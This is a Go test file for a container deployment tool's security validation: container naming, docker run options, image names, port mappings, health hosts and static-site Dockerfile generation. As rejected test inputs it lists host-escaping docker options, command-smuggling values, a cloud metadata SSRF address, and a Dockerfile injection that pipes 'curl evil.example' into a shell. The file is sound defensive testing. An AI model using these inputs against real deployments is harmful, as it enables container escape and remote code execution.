package deploy

import (
	"strings"
	"testing"

	"github.com/dockfin/dockfin/internal/store"
	"github.com/google/uuid"
)

func TestRouterNameUniquePerApp(t *testing.T) {
	p := &Pipeline{}
	id1 := uuid.MustParse("11111111-2222-3333-4444-555555555555")
	id2 := uuid.MustParse("99999999-2222-3333-4444-555555555555")
	mk := func(id uuid.UUID) string {
		app := &store.Application{ID: id, Name: "web", FQDN: "web.example.com", PortsExposes: "80"}
		return strings.Join(p.proxyLabelArgs(app, "traefik"), "\n")
	}
	a, b := mk(id1), mk(id2)
	if !strings.Contains(a, "routers.web-11111111.") || !strings.Contains(b, "routers.web-99999999.") {
		t.Fatalf("router names not unique per app:\n%s\n%s", a, b)
	}
}

func TestCustomContainerNameCannotClaimOthers(t *testing.T) {
	id := uuid.MustParse("aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee")
	for _, custom := range []string{
		"dockfin-proxy", "proxy", "maintenance",
		"dockfin-11111111-2222-3333-4444-555555555555",
		"web-new", "web-cutover",
	} {
		app := &store.Application{ID: id, IsConsistentContainerNameEnabled: true, CustomInternalName: custom}
		got := containerNameFor(Request{App: app})
		if got != "dockfin-"+id.String() {
			t.Fatalf("custom %q claimed %q", custom, got)
		}
	}
	app := &store.Application{ID: id, IsConsistentContainerNameEnabled: true, CustomInternalName: "my-web"}
	if got := containerNameFor(Request{App: app}); got != "dockfin-my-web" {
		t.Fatalf("legit custom name: %q", got)
	}
}

func TestValidateCustomDockerRunOptions(t *testing.T) {
	for _, raw := range []string{
		"--privileged", "--privileged=true", "-v /:/host", "-v/:/host",
		"--volume=/:/host", "--network host", "--net=host", "--pid=host",
		"--cap-add SYS_ADMIN", "--device /dev/sda", "--name victim",
		"-l traefik.enable=true", "--label=traefik.enable=true",
		"-p 80:80", "--security-opt seccomp=unconfined",
	} {
		if err := validateCustomDockerRunOptions(splitDockerRunOptions(raw)); err == nil {
			t.Fatalf("host-escaping option accepted: %q", raw)
		}
	}
	for _, raw := range []string{"--cap-drop ALL", "--read-only", "--tmpfs /tmp", "--user 1000:1000", "--init"} {
		if err := validateCustomDockerRunOptions(splitDockerRunOptions(raw)); err != nil {
			t.Fatalf("benign option rejected: %q: %v", raw, err)
		}
	}
}

func TestOwnContainerTarget(t *testing.T) {
	id := uuid.MustParse("aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee")
	req := Request{App: &store.Application{ID: id}}
	if !ownContainerTarget(req, "dockfin-"+id.String()) {
		t.Fatal("own container rejected")
	}
	if !ownContainerTarget(req, "dockfin-aaaaaaaa-web-1") {
		t.Fatal("own compose container rejected")
	}
	for _, other := range []string{
		"dockfin-proxy", "dockfin-11111111-2222-3333-4444-555555555555",
		"dockfin-99999999-web-1", "postgres", "",
	} {
		if ownContainerTarget(req, other) {
			t.Fatalf("foreign container accepted: %q", other)
		}
	}
}

func TestValidPortMappingAndAlias(t *testing.T) {
	for _, ok := range []string{"80:80", "127.0.0.1:8080:80", ":3000", "53:53/udp"} {
		if !validPortMapping(ok) {
			t.Fatalf("mapping %q rejected", ok)
		}
	}
	for _, bad := range []string{"99999:80", "80:0", "abc:80", "1.2.3.4.5:80:80", "80:80/evil", "80"} {
		if validPortMapping(bad) {
			t.Fatalf("mapping %q accepted", bad)
		}
	}
	for _, bad := range []string{"dockfin", "dockfin-proxy", "traefik", "-bad", "bad-", "a b"} {
		if validNetworkAlias(bad) {
			t.Fatalf("alias %q accepted", bad)
		}
	}
	if !validNetworkAlias("my-db") {
		t.Fatal("alias my-db rejected")
	}
}

func TestValidImageNameTag(t *testing.T) {
	for _, ok := range []string{"nginx", "ghcr.io/acme/app", "localhost:5000/app",
		"app@sha256:" + strings.Repeat("a", 64)} {
		if !validImageName(ok) {
			t.Fatalf("image %q rejected", ok)
		}
	}
	for _, bad := range []string{"--privileged", "-v=/:/host", "app;id", "app//x", "app..x",
		"app@sha256:xyz", "app:", ""} {
		if validImageName(bad) {
			t.Fatalf("image %q accepted", bad)
		}
	}
	if !validImageTag("v1.2.3") || validImageTag("-bad") || validImageTag("a b") {
		t.Fatal("tag validation wrong")
	}
}

func TestStripURLCredentials(t *testing.T) {
	if got := stripURLCredentials("https://x-access-token:secret@github.com/acme/app.git"); got != "https://github.com/acme/app.git" {
		t.Fatalf("got %q", got)
	}
	if got := stripURLCredentials("git@github.com:acme/app.git"); got != "git@github.com:acme/app.git" {
		t.Fatalf("ssh url mangled: %q", got)
	}
}

func TestStaticPublishDirAndDotfileDeny(t *testing.T) {
	app := &store.Application{PublishDirectory: "dist\nRUN curl evil.example | sh"}
	dockerfile, nginx := buildStaticDockerfile(app)
	if strings.Contains(dockerfile, "curl evil") {
		t.Fatalf("Dockerfile injection via publish directory:\n%s", dockerfile)
	}
	if !strings.Contains(nginx, "deny all") {
		t.Fatalf("dotfiles not denied:\n%s", nginx)
	}
	app.PublishDirectory = "../../etc"
	dockerfile, _ = buildStaticDockerfile(app)
	if strings.Contains(dockerfile, "..") {
		t.Fatalf("publish dir escapes context:\n%s", dockerfile)
	}
}

func TestFirstPortForms(t *testing.T) {
	if firstPort("3000:80") != "80" || firstPort("8080") != "8080" ||
		firstPort("junk") != "80" || firstPort("99999") != "80" {
		t.Fatal("firstPort wrong")
	}
}

func TestHealthHostValidation(t *testing.T) {
	for _, bad := range []string{"x@169.254.169.254", "169.254.169.254/latest", "a#b", "a b", ""} {
		if validHealthHost(bad) {
			t.Fatalf("health host %q accepted", bad)
		}
	}
	for _, ok := range []string{"localhost", "127.0.0.1", "my-app.internal"} {
		if !validHealthHost(ok) {
			t.Fatalf("health host %q rejected", ok)
		}
	}
}

func TestLimitAndRestartValidation(t *testing.T) {
	p := &Pipeline{}
	app := &store.Application{LimitsMemory: "1g;id", LimitsCpus: "2", CustomDockerRestartPolicy: "always --privileged"}
	args := p.limitArgs(app)
	if strings.Contains(strings.Join(args, " "), ";") || !strings.Contains(strings.Join(args, " "), "--cpus 2") {
		t.Fatalf("limit args %v", args)
	}
	if restartPolicy(app) != "unless-stopped" {
		t.Fatalf("restart policy %q", restartPolicy(app))
	}
}
